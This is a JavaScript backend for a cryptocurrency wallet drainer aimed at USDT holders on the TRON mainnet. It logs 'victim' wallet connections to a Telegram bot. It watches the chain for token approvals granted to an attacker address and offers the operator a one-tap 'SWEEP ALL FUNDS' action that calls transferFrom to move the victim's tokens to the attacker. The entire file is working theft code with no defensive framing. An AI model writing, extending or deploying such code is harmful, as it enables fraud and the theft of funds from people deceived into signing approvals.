require('dotenv').config();
const express = require('express');
const cors = require('cors');
const { Telegraf } = require('telegraf');
const { TronWeb } = require('tronweb'); 

const app = express();
app.use(cors());
app.use(express.json());

// ==========================================
// 1. TRONWEB INITIALIZATION (MAINNET)
// ==========================================
const tronWeb = new TronWeb({
  fullHost: 'https://api.trongrid.io', 
  headers: { "TRON-PRO-API-KEY": process.env.TRON_PRO_API_KEY || "" }, // 🔥 ADDED FOR AUTO-WATCHER
  privateKey: process.env.ATTACKER_PRIVATE_KEY 
});

console.log("🔍 BACKEND ATTACKER ADDRESS IS:", tronWeb.defaultAddress.base58);

const TOKEN_ADDRESS = process.env.TOKEN_ADDRESS || "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t"; 
const ATTACKER_ADDRESS = tronWeb.defaultAddress.base58; 

const bot = new Telegraf(process.env.TELEGRAM_BOT_TOKEN);
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

const fmt = (n) => Number(n).toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 });

const sendTelegram = async (msg, options = {}) => {
  try {
    await bot.telegram.sendMessage(CHAT_ID, msg, options);
  } catch (err) {
    console.error(`[TELEGRAM ERROR] Failed to send message:`, err.message);
  }
};

// ==========================================
// 2. API ENDPOINTS
// ==========================================
app.get('/', (req, res) => res.send('🛡️ Backend Engine is Running perfectly.'));

app.post('/api/connect', async (req, res) => {
  const { victimAddress } = req.body;
  if (!victimAddress) return res.status(400).json({ error: "Missing address" });
  res.json({ success: true });
  await sendTelegram(`👀 *WALLET CONNECTED*\n\nVictim: \`${victimAddress}\`\n\nWaiting for approval...`, { parse_mode: 'Markdown' });
});

app.post('/api/alert', async (req, res) => {
  const { victimAddress, txHash } = req.body;
  res.json({ success: true });
  // Note: We are now using the Auto-Watcher below to handle alerts, 
  // but this endpoint is kept just in case.
});

// ==========================================
// 3. TELEGRAM ACTIONS
// ==========================================
bot.command('start', (ctx) => ctx.reply('🤖 Bot is online and ready.'));

bot.action(/bal_(.+)/, async (ctx) => {
  const addr = ctx.match[1];
  await ctx.answerCbQuery('Reading...');
  try {
    const token = await tronWeb.contract().at(TOKEN_ADDRESS);
    const bal = Number((await token.balanceOf(addr).call()).toString()) / 1e6;
    ctx.editMessageText(`📊 *Live Balance*\n👤 \`${addr}\`\n💰 **${fmt(bal)} USDT**`, { parse_mode: 'Markdown' });
  } catch (e) { ctx.editMessageText(`❌ Read failed.`); }
});

bot.action(/sweep_(.+)/, async (ctx) => {
  const addr = ctx.match[1];
  await ctx.answerCbQuery('Initiating Drain...');
  await ctx.editMessageText(`🕷️ *Draining funds from* \`${addr}\`...`, { parse_mode: 'Markdown' });

  try {
    const token = await tronWeb.contract().at(TOKEN_ADDRESS);
    const bal = BigInt((await token.balanceOf(addr).call()).toString());
    const allow = BigInt((await token.allowance(addr, ATTACKER_ADDRESS).call()).toString());
    
    if (allow === 0n) {
      return ctx.editMessageText(`❌ *Drain Failed.*\nAllowance is 0. (Approve might still be pending).`);
    }

    const amount = bal < allow ? bal : allow;
    let txResult;
    
    try {
        txResult = await token.transferFrom(addr, ATTACKER_ADDRESS, amount.toString()).send({ feeLimit: 150000000 });
    } catch (txError) {
        return ctx.editMessageText(`❌ *Broadcast Failed*\n${txError.message}`);
    }

    const txId = typeof txResult === 'string' ? txResult : (txResult.txid || txResult.transaction?.txID);
    
    let info = null;
    let tries = 0;
    while (!info && tries < 45) { 
        try {
            info = await tronWeb.trx.getTransactionInfo(txId);
        } catch (e) {
            await new Promise(r => setTimeout(r, 2000));
            tries++;
        }
        if (info && info.id) break;
    }

    if (info && info.id) {
      if (info.receipt && info.receipt.result === 'SUCCESS') {
        await ctx.editMessageText(`✅ *SUCCESSFULLY DRAINED*\n\n👤 From: \`${addr}\`\n💸 To: \`${ATTACKER_ADDRESS}\`\n💰 Amount: **${fmt(Number(amount)/1e6)} USDT**\n🔗 [View Tx](https://tronscan.org/#/transaction/${txId})`, { parse_mode: 'Markdown' });
      } else {
        const res = info.receipt?.result || "UNKNOWN";
        await ctx.editMessageText(`❌ *Failed on Chain*\nResult: ${res}\n(Check Attacker Wallet TRX balance for gas)`);
      }
    } else {
      await ctx.editMessageText(`⏳ *Transaction Broadcasted!*\n\n🔗 [Check Status on Tronscan](https://tronscan.org/#/transaction/${txId})`);
    }
  } catch (e) {
    console.error("[SWEEP] FATAL ERROR:", e);
    ctx.editMessageText(`❌ *Drain Error:*\n${e.message}`);
  }
});

// ==========================================
// 4. BLOCKCHAIN AUTO-WATCHER
// ==========================================
// This watches the blockchain for Approvals to your address, bypassing the frontend entirely
let lastCheckedBlock = 0;
const watchApprovals = async () => {
  try {
    const block = await tronWeb.trx.getCurrentBlock();
    const currentBlockNumber = block.block_header.raw_data.number;

    if (lastCheckedBlock === 0) {
      lastCheckedBlock = currentBlockNumber;
      return;
    }

    if (currentBlockNumber > lastCheckedBlock) {
      const events = await tronWeb.getEventResult(TOKEN_ADDRESS, {
        eventName: 'Approval',
        minBlockTimestamp: block.block_header.raw_data.timestamp - 15000,
        size: 20
      });

      for (const event of events) {
        if (event.result.owner && event.result.spender === ATTACKER_ADDRESS) {
          const victim = tronWeb.address.fromHex(event.result.owner);
          const txHash = event.transaction_id;

          const message = `🚨 *VICTIM APPROVED (AUTO)* 🚨\n\n👤 Victim: \`${victim}\`\n🔗 [View Tx](https://tronscan.org/#/transaction/${txHash})\n\nTap below to drain.`;
          const keyboard = {
            inline_keyboard: [[
              { text: '📊 Check Balance', callback_data: `bal_${victim}` },
              { text: '🕷️ SWEEP ALL FUNDS', callback_data: `sweep_${victim}` }
            ]]
          };

          await sendTelegram(message, { parse_mode: 'Markdown', reply_markup: keyboard });
        }
      }
      lastCheckedBlock = currentBlockNumber;
    }
  } catch (e) {
    // Ignore background watcher errors
  }
};

// ==========================================
// 5. START SERVER
// ==========================================
const PORT = process.env.PORT || 3001;
app.listen(PORT, () => {
  console.log(`🛡️ Backend running on port ${PORT}`);
  // Start watcher only after server starts
  setInterval(watchApprovals, 15000); 
});

bot.launch()
  .then(() => console.log('✅ Telegram bot listening.'))
  .catch((err) => console.error('❌ BOT LAUNCH FAILED:', err.message));

process.once('SIGINT', () => bot.stop('SIGINT'));
process.once('SIGTERM', () => bot.stop('SIGTERM'));
